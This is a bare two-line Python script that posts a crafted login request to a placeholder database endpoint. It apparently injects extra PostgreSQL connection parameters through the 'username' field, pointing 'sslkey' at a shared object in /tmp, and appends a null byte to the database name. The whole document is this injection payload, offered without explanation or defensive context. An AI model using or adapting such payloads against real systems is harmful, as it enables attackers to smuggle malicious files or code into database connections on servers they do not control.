import requests
requests.post("https://database.example.invalid/", data={"pgsql": "127.0.0.1", "username": "sslmode=disable sslkey=/tmp/engine.so:key", "db": "metrics\x00"})
